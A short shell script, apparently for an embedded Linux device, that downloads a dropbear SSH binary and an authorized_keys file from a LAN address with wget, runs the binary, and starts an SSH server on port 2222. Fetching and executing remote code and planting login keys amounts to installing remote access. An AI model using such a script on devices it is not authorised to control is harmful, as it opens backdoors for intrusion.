#!/bin/sh
echo SSH_START
R=/tmp/dropbearmulti
if [ ! -s $R ]; then wget -q -O $R http://192.168.1.69:8080/dropbearmulti; fi
if [ ! -s $R ]; then echo WGET_FAIL; exit 1; fi
chmod +x $R
echo BIN_OK_$(wc -c < $R)
mkdir -p /tmp/root/.ssh
chmod 700 /tmp/root /tmp/root/.ssh
wget -q -O /tmp/root/.ssh/authorized_keys http://192.168.1.69:8080/authorized_keys.pub
chmod 600 /tmp/root/.ssh/authorized_keys
echo AKEYS_$(wc -c < /tmp/root/.ssh/authorized_keys)
if [ ! -s /tmp/db_ed25519 ]; then $R dropbearkey -t ed25519 -f /tmp/db_ed25519 2>&1 | grep -i finger; fi
killall dropbearmulti 2>/dev/null; sleep 1
$R dropbear -p 2222 -r /tmp/db_ed25519 -E -P /tmp/dropbear.pid 2>/tmp/dropbear.log &
sleep 2
echo LISTEN:; netstat -lnt 2>/dev/null | grep :2222
echo LOG:; cat /tmp/dropbear.log 2>/dev/null | tail -3
echo SSH_DONE
